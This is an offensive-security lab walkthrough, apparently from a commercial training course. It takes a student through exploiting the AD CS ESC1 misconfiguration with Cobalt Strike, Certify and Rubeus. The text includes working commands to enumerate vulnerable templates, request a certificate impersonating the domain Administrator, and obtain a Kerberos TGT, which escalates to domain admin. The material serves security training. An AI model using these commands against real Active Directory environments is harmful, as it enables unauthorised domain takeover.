!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to identify and exploit ESC1.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

<br />

> [!NOTE]
> @lab.Activity(beacon)

===

1. [ ] Launch Cobalt Strike and connect to the team server.
2. [ ] Interact with the medium-integrity Beacon.
3. [ ] Enumerate the certificate authority for vulnerable templates.

    ```Beacon-nocolor
    execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins --quiet
    ```

	> [!HINT] This should reveal a template called *ESC1*.

1. [ ] Request a certificate, specifying the default domain Administrator's *UserPrincipalName* in the certificate's Subject Alternative Name (SAN).

    ```Beacon-nocolor
    execute-assembly C:\Tools\Certify\Certify\bin\Release\Certify.exe request --ca "lon-cs-1.contoso.com\CONTOSO Root CA" --template ESC1 --upn Administrator --quiet
    ```

1. [ ] Use Rubeus to request a TGT for Administrator.

    ```Beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:Administrator /domain:CONTOSO.COM /certificate:[CERT] /enctype:aes256 /nowrap
    ```

<br />

> [!KNOWLEDGE] In this lab, you have learned how to identify and exploit ESC1 to gain domain admin privileges.